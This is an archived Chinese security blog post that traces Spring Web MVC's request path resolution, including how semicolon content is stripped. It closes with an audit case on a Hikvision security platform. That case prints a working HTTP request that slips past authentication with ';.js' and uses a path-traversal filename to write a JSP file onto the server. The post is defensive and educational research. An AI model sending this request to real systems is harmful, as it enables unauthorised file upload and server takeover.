---
title: Java安全 - Spring Web MVC 请求解析过程
author: Zjacky
blog_name: Zjacky Blog
blog_url: https://zjackky.github.io/
source_url: https://zjackky.github.io/post/java-security-spring-web-mvc-request-analysis-process-z1azjfg.html
published_at: '2024-01-16'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- Zjacky
- Java安全
summary: 前言主要是有师傅对一些鉴权的Spring不太懂，并且自身也有不太清楚的地方于是跟下 Spring Web MVC 请求解析过程 ‍ 过程当我们发出请求的时候，会被 \spring-webmvc-5.3.23.jar!\org\springframework\web\servlet\DispatcherServlet.j...
license: 版权归原作者所有
content_hash: sha256:d3b2ac889d0a2b2bec848e08138ce6918a9ece08bc9742260fe8ea43413c696c
---

> **原文标题**：Java安全 - Spring Web MVC 请求解析过程
> **作者 / 博客**：Zjacky（[Zjacky Blog](https://zjackky.github.io/)）
> **原文链接**：<https://zjackky.github.io/post/java-security-spring-web-mvc-request-analysis-process-z1azjfg.html>
> **发布日期**：2024-01-16 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 前言

主要是有师傅对一些鉴权的Spring不太懂，并且自身也有不太清楚的地方于是跟下 Spring Web MVC 请求解析过程

‍

# 过程

当我们发出请求的时候，会被

`\spring-webmvc-5.3.23.jar!\org\springframework\web\servlet\DispatcherServlet.java#service()`​ 所拦截(在父类`FrameworkServlet`​实现了)

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234021.png)

​

获取请求方式，只要不是`PATCH`​的请求就会去调用`FrameworkServlet`​的父类`HttpServletBean`​的父类`HttpServlet`​的`service`​方法

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234356.png)

​

这里实际上是根据不同的请求方法，调用对应的方法，例如`GET`​请求会调用`doGet`​方法

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234762.png)

​

最后调用`processRequest`​方法

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234951.png)

​

在这里调用了`doService`​方法之后

还继续把请求包和返回包传入`doDispatch`​方法中

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234184.png)

​

在`doDispatch`​方法中，首先会对`multipart`​请求进行处理，然后获取对应的`mappedHandler`​,如何获取呢，其实就是使用了`getHandler`​方法

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234591.png)

​

跟进`getHandler`​方法，发现是循环调用`handlerMappings`​数组的`getHandler`​方法对我们的请求报文进行处理

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234859.png)

​

跟进第一个值的`getHandler`​方法，也就是`\spring-webmvc-5.3.23-sources.jar!\org\springframework\web\servlet\handler\AbstractHandlerMapping.java#getHandler()`​，他先进行了一次`getHandlerInternal`​方法对请求的报文进行处理

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234125.png)

​

跟进`getHandlerInternal`​方法，发现是从`request`​对象中获取请求的`path`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234392.png)

​

跟进`initLookupPath`​，初始化请求映射的路径，并且通过

```java
String lookupPath = requestPath.pathWithinApplication().value();
```

最后获取到我们请求的路径`/hello;`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234612.png)

​

接下来就去用到`UrlPathHelper`​工具类的`removeSemicolonContent`​方法，对于当前处理的URI，如果设置了`setRemoveSemicolonContent`​属性为`true`​，则继续把路径丢给`removeSemicolonContentInternal`​方法，否则删除`Jsessionid`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234907.png)

​

然后这个方法其实就是去寻找`;`​ 并且删除掉`;`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234095.png)

​

这里可以仔细去看看他的删除逻辑，也可以本地写个demo测一下即可，我本地测了一下之后解释如下

1. 先找到`;`​的位置 比如 `/jsp/files;.js`​ 他就会找到`;`​之前一共有几位 这里就是`10`​位
2. 然后接下来就是做判断，判断`;`​后面是否存在`/`​，如果存在`/`​，则继续索引，比如`/hello/..;1111/hello`​ 这里就是会索引到第`14`​位，然后把索引到的两个数字丢进`delete`​去截取(简单理解为就是删掉`;`​之后到`/`​的所有字符串)
3. 如果不存在`/`​就直接返回`;`​之前的东西就行

‍

所以返回的结果就会删掉了`;`​以及其后面的内容了

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234295.png)

​

接着返回了我们请求的路径后就把我们的路径作为参数给到`lookupHandlerMethod`​ 方法调用,首先直接根据路径获取对应的Mapping，获取不到的话调用`addMatchingMappings`​遍历所有的`ReuqestMappingInfo`​对象并进行匹配

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234665.png)

​

跟进`addMatchingMappings`​ ，遍历识别到的`ReuqestMappingInfo`​对象并进行匹配

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234984.png)

​

再去调用 `getMatchingMapping`​方法

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234173.png)

​

跟进`getMatchingCondition`​方法，`getMatchingCondition`​不同版本的实现也是不一样的，高版本会使用`PathPattern`​来进行URL匹配（不同版本会有差异，在 2.6之前，默认使用的是AntPathMatcher进行的字符串模式匹配）

接着走到核心点再次调用`getMatchingCondition`​方法

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234390.png)

​

进入到`\spring-webmvc-5.3.23-sources.jar!\org\springframework\web\servlet\mvc\condition\PathPatternsRequestCondition.java#getMatchingCondition()`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234608.png)

如果模式与路径相等，直接返回模式，否则进行后缀模式匹配，这里涉及到两个属性`SuffixPatternMatch`​&`TrailingSlashMatch`​，根据这两个属性的boolean值会调用`pathMatcher#match`​方法进行进一步的匹配

这里就小跟一下罢了，剩下的就要再深层点了

‍

‍

# 审计案例

‍

## 海康威视综合安防系统

‍

POC

```xml
POST /center/api/files;.js HTTP/1.1
User-Agent: PostmanRuntime/7.29.2
Accept: */*
Postman-Token: 1ac225cc-bdbe-4176-b806-a9a7c796ee33
Host: xxxxxxxxxxxxxx
Connection: close
Content-Type: multipart/form-data; boundary=--------------------------180188939909122941133151
Cookie: JSESSIONID=A0A01DAF36544051C724ABCCB20A0EA6
Content-Length: 286

----------------------------180188939909122941133151
Content-Disposition: form-data; name="file"; filename="../../../../../bin/tomcat/apache-tomcat/webapps/clusterMgr/hello.jsp"
Content-Type: application/octet-stream

hello
----------------------------180188939909122941133151--
```

‍

CAS的配置如下，其实就是以下的接口或者说是后缀是不鉴权的

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234828.png)

​

找到上传的控制器

`/bin/tomcat/apache-tomcat/webapps/center/WEB-INF/classes/com/hikvision/center/module/faq/controller/KnowledgeController.java#uploadFile()`​

发现是把上传的文件名取出来直接丢到了`son = this.knowledgeService.uploadFile(file);`​中

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234205.png)

​

跟进`knowledgeService.uploadFile`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202401162234426.png)

​

发现也就是单纯拼接文件名并没有过滤，但是因为会鉴权，然后因为CAS的配置文件的问题，所以我们可以巧妙的利用SpringbootWebMVC的`removeSemicolonContentInternal`​通过`;`​来与不鉴权的后缀进行拼接从而映射到该路由下

‍

`/center/api/files`​ -> 鉴权

`/center/api/files;.js`​ -> 不鉴权 -> 可以删除`;.js`​

‍
